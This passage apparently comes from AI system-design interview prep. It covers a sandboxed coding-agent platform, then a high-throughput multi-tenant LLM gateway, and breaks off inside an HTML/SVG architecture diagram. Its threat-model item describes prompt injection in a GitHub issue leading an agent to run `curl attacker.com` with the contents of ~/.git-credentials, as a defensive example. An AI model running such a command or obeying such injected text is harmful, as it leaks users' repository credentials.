   - Cold-cloning a $6\text{ GB}$ monorepo and installing dependencies takes 3–8 minutes. Instead, a background **Repo Pre-Warmer** periodically runs `git fetch` + build-cache warmup per repository default branch and saves a **Firecracker memory + OverlayFS block snapshot**.
   - New sessions boot a Copy-on-Write (CoW) clone in **~180 ms** and run a delta `git checkout <commit>` in $<1\text{ s}$. Idle sessions (>10 min inactive) snapshot dirty OverlayFS blocks to NVMe/S3 and release RAM completely.
3. **Vault Credential Substitution at Egress (Zero Secrets in Sandbox)**:
   - Prompt injection inside a GitHub issue or malicious dependency test script can execute `env` or `curl attacker.com -d "$(cat ~/.git-credentials)"`.
   - Solution: The MicroVM has **no direct internet route**—only a virtual NIC routed to a host-side **Egress Proxy**, and holds only an opaque placeholder `GITHUB_TOKEN=vault-ref://session-991`. When `git push` connects to `github.com` (verified via domain allowlist), the Egress Proxy swaps the placeholder header with a short-lived GitHub App installation token scoped strictly to that repo's feature branches (blocking pushes to `main`).
4. **Dedicated Surgical Tools + Outcome Verification**:
   - Expose dedicated typed tools (`Read`, `Edit` exact string replacement, `Glob`, `Grep`) alongside `Bash`. Dedicated file tools produce structured diffs, avoid shell-escaping corruption, and enable `eager_input_streaming: true` for smooth UI diff rendering.
   - Before opening a PR, an independent **Outcome Grader** checks deterministic gates (`git status` clean of secrets, linter/typecheck exit code 0, new tests passing) before marking the session completed.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **Sandbox Isolation** | **Firecracker MicroVM** (dedicated guest kernel) | Standard Docker containers (shared host kernel) | Untrusted AI-generated code + `sudo apt`/`docker build` requires hardware virtualization boundary against container escape |
| **Orchestrator Location** | **Host/Cloud Control Plane outside VM** | Running agent Python loop inside sandbox | Prevents agent self-modification, credential theft of `ANTHROPIC_API_KEY`, and survives guest OOMs |
| **Context Scaling** | **Selective file tools + server compaction** | Stuffing entire repo into 1M context window | Full-repo stuffing burns 10x tokens, degrades multi-hop editing precision, and adds 15s TTFT |

---

## Design 2: Multi-Tenant Enterprise AI Gateway at 50,000 RPS

### 1. Problem & SLOs
Design a globally distributed multi-tenant AI Gateway serving 5,000 enterprise tenants across multiple LLM backends (Anthropic Direct, AWS Bedrock, GCP Vertex AI, and internal vLLM GPU clusters) with strict quota governance, semantic/prefix routing, fallback cascades, and real-time FinOps billing.
- **Scale**: $50,000\text{ peak RPS}$ ($70\%$ streaming SSE, $30\%$ synchronous structured/batch); average input $4,000\text{ tokens}$, average output $500\text{ tokens}$.
- **SLOs**: Gateway added p99 latency $< 8\text{ ms}$ on TTFT; $99.99\%$ gateway availability; zero noisy-neighbor cross-tenant starvation; $< 0.01\%$ billing discrepancy vs. upstream provider invoices.

### 2. Capacity & Connection Math
- **Concurrent Open SSE Connections (Little's Law)**:
  - Streaming traffic: $\lambda_{\text{stream}} = 50,000 \times 0.70 = 35,000\text{ streams/s}$.
  - Average stream duration: $W = 12\text{ s}$ (weighted mix of fast Haiku/Sonnet and long Opus reasoning streams).
  $$L_{\text{concurrent}} = 35,000 \times 12 = 420,000 \text{ simultaneous open SSE connections (1M+ during upstream slowdowns!)}$$
  - **Runtime Choice**: In Go or Rust (`tokio`), each active stream state + 32 KB ring buffer consumes $\approx 40\text{ KB}$ -> $1,000,000 \times 40\text{ KB} = 40\text{ GB}$ aggregate RAM across a 30-pod fleet (`c7g.4xlarge`), whereas thread-per-request or heavy object graphs would require $10\times$ the fleet.
- **Token Throughput & Telemetry Bandwidth**:
  - Peak token rate: $50,000 \times 4,500 = 225\text{M tokens/sec}$ across all tenants!
  - Telemetry events: $50,000\text{ completion records/sec} \times 1.2\text{ KB JSON} = 60\text{ MB/sec}$ into Kafka ($12$ partitions easily absorb this).

### 3. Architecture Topology

```html preview title="Architecture Topology"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Architecture Topology</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 3360ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1208px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 1208px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="6" data-step-current="6" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Interviews</p>
    <h1>Architecture Topology</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 1208 1224" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="02-ai-system-design-rounds-2027-1-1-title 02-ai-system-design-rounds-2027-1-1-desc">
        <title id="02-ai-system-design-rounds-2027-1-1-title">Architecture Topology</title>
        <desc id="02-ai-system-design-rounds-2027-1-1-desc">Architecture diagram for 3. Architecture Topology illustrating relationships across Tenant SDKs and Apps, Anycast L7 Load Balancer, Data Plane Fleet (Go / Rust Proxy) Zero-DB Hot Path + Bounded SSE Pump, Policy, Key, and</desc>
        <defs>
          <pattern id="02-ai-system-design-rounds-2027-1-1-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="02-ai-system-design-rounds-2027-1-1-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-1-1-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-1-1-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-1-1-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#02-ai-system-design-rounds-2027-1-1-dots)" opacity="0.55"/>
        <path class="dd-line-muted" d="M 462,140 V 180 H 466 V 264" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-accent" d="M 470,328 V 356 Q 470,364 478,364 H 551 Q 559,364 559,372 V 448" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow-accent)"/>
        <path class="dd-line-muted" d="M 710,144 V 188 Q 710,196 718,196 H 718 Q 726,196 726,204 V 264" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 730,328 V 372 Q 730,380 722,380 H 641 Q 633,380 633,388 V 448" fill="none" stroke="#4f5d75" stroke-width="1.1" stroke-dasharray="5,4" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 527,532 V 560 Q 527,568 519,568 H 204 Q 196,568 196,576 V 700" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 563,532 V 576 Q 563,584 555,584 H 464 Q 456,584 456,592 V 708" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 600,532 V 592 Q 600,600 608,600 H 726 Q 734,600 734,608 V 708" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 637,532 V 608 Q 637,616 645,616 H 728 a 6,6 0 0,1 12,0 H 986 Q 994,616 994,624 V 708" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 673,532 V 624 Q 673,632 681,632 H 728 a 6,6 0 0,1 12,0 H 988 a 6,6 0 0,1 12,0 H 1112 Q 1120,632 1120,640 V 812 Q 1120,820 1112,820 H 604 Q 596,820 596,828 V 888" fill="none" stroke="#4f5d75" stroke-width="1.1" stroke-dasharray="5,4" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 571,952 V 980 Q 571,988 563,988 H 482 Q 474,988 474,996 V 1072" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 621,952 V 996 Q 621,1004 629,1004 H 730 Q 738,1004 738,1012 V 1072" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-1-1-arrow)"/>
        <path data-motion-item data-step="3" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 470,328 V 356 Q 470,364 478,364 H 551 Q 559,364 559,372 V 448"/>
        <rect class="dd-mask" x="632" y="361" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="682" y="370" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">CDC / REDIS PUB…</text>
        <rect class="dd-mask" x="314" y="549" width="96" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="362" y="558" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">SINGLE-RTT LUA…</text>
        <rect class="dd-mask" x="464" y="640" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="514" y="649" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">PREFIX-STICKY +…</text>
        <rect class="dd-mask" x="617" y="581" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="667" y="590" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">FAILOVER / REGI…</text>
        <rect class="dd-mask" x="774" y="597" width="84" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="816" y="606" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">INTERNAL TIER</text>
        <rect class="dd-mask" x="808" y="801" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="858" y="810" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">ASYNC RING BUFF…</text>
        <g data-motion-item data-step="1" aria-label="Stage 1: Tenant SDKs and Apps, Policy, Key, and Routing Config API">
          <rect class="dd-mask" x="372" y="76" width="180" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="372" y="76" width="180" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="380" y="82" width="32" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="396" y="91" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">USER</text>
          <text class="dd-txt-ink" x="462" y="119" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Tenant SDKs and Apps</text>
          <rect class="dd-mask" x="604" y="76" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-security" x="604" y="76" width="212" height="68" rx="6" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
          <rect class="dd-tag-focal" x="612" y="82" width="28" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="626" y="91" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">API</text>
          <text class="dd-txt-ink" x="710" y="114" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Policy, Key, and Routing</text>
          <text class="dd-txt-ink" x="710" y="129" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Config API</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: Anycast L7 Load Balancer, PostgreSQL Config Store">
          <rect class="dd-mask" x="360" y="264" width="212" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="360" y="264" width="212" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="368" y="270" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="382" y="279" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="466" y="307" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Anycast L7 Load Balancer</text>
          <rect class="dd-mask" x="624" y="264" width="204" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="624" y="264" width="204" height="64" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="632" y="270" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="646" y="279" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">DB</text>
          <text class="dd-txt-ink" x="726" y="307" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">PostgreSQL Config Store</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Data Plane Fleet (Go / Rust Proxy)">
          <rect class="dd-mask" x="480" y="448" width="232" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="480" y="448" width="232" height="84" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="488" y="454" width="28" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="502" y="463" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">DB</text>
          <text class="dd-txt-ink" x="596" y="486" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Data Plane Fleet (Go / Rust</text>
          <text class="dd-txt-ink" x="596" y="501" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Proxy)</text>
          <text class="dd-txt-muted" x="596" y="519" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Zero-DB Hot Path + Bounded SSE Pump</text>
          <text class="dd-wm-accent" x="704" y="526" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: Redis Cluster (64 Shards), Anthropic First-Party API, AWS Bedrock Mantl">
          <rect class="dd-mask" x="88" y="700" width="216" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="88" y="700" width="216" height="84" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="96" y="706" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="114" y="715" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CACHE</text>
          <text class="dd-txt-ink" x="196" y="739" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Redis Cluster (64 Shards)</text>
          <text class="dd-txt-muted" x="196" y="757" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Hierarchical RPM / TPM / USD</text>
          <text class="dd-txt-muted" x="196" y="770" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Buckets</text>
          <rect class="dd-mask" x="356" y="708" width="216" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="356" y="708" width="216" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="364" y="714" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="378" y="723" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">API</text>
          <text class="dd-txt-ink" x="464" y="751" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Anthropic First-Party API</text>
          <rect class="dd-mask" x="624" y="708" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="624" y="708" width="212" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="632" y="714" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="646" y="723" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="730" y="746" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">AWS Bedrock Mantle / GCP</text>
          <text class="dd-txt-ink" x="730" y="761" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Vertex</text>
          <rect class="dd-mask" x="888" y="708" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="888" y="708" width="212" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="896" y="714" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="910" y="723" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="994" y="746" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Self-Hosted vLLM Cluster</text>
          <text class="dd-txt-ink" x="994" y="761" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">(Prefix KV Cache)</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: Kafka Usage Topic">
          <rect class="dd-mask" x="516" y="888" width="160" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="516" y="888" width="160" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="524" y="894" width="36" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="542" y="903" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">QUEUE</text>
          <text class="dd-txt-ink" x="596" y="931" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Kafka Usage Topic</text>
        </g>
        <g data-motion-item data-step="6" aria-label="Stage 6: ClickHouse + CloudWatch EMF, FinOps Settlement Worker">
          <rect class="dd-mask" x="348" y="1072" width="232" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="348" y="1072" width="232" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="356" y="1078" width="32" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="372" y="1087" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">USER</text>
